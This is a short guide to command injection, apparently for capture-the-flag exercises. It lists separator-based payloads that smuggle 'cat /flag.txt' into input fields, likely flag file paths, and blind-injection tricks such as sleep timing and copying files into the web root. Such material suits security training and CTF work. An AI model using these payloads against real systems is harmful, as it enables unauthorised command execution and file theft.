# Attack Guide: Command Injection / RCE
Tags: command_injection, command injection, rce, remote code execution, os command

## Strategy
1. Find inputs passed to OS commands: filename, host, ip, cmd, ping, search, url.
2. Try appending command separators to the input value: semicolon+command, pipe+command, backtick+command.
3. Test with a simple command (id, whoami) first before trying file reads.
4. For blind injection: use a time-based check (sleep for a few seconds) to confirm execution.
5. Once confirmed: read the flag with cat /flag.txt or cat /app/flag.txt.

## Payloads
- Semicolon: 127.0.0.1; cat /flag.txt
- Pipe: 127.0.0.1 | cat /flag.txt
- AND: 127.0.0.1 && cat /flag.txt
- Backtick: 127.0.0.1 `cat /flag.txt`
- Newline: 127.0.0.1%0acat /flag.txt
- $() subshell: $(cat /flag.txt)

## Flag File Locations (try ALL of these)
- /flag.txt, /FLAG.txt, /flag, /FLAG
- /app/flag.txt, /var/www/html/flag.txt
- /tmp/flag, /tmp/flag.txt, /tmp/FLAG.txt
- /root/flag.txt, /opt/flag.txt
- Run `ls /` first to find the flag file if standard paths fail.
- Run `env` or `printenv` — the flag may be in an environment variable.

## Blind Command Injection
If output is not reflected:
1. Time-based: 127.0.0.1; sleep 5 — if response delays 5 seconds, injection works.
2. Data exfil via error: 127.0.0.1; cat /flag.txt 1>&2
3. Redirect to page: 127.0.0.1; cp /flag.txt /var/www/html/out.txt
4. Try different output streams: 127.0.0.1 | cat /flag.txt 2>&1
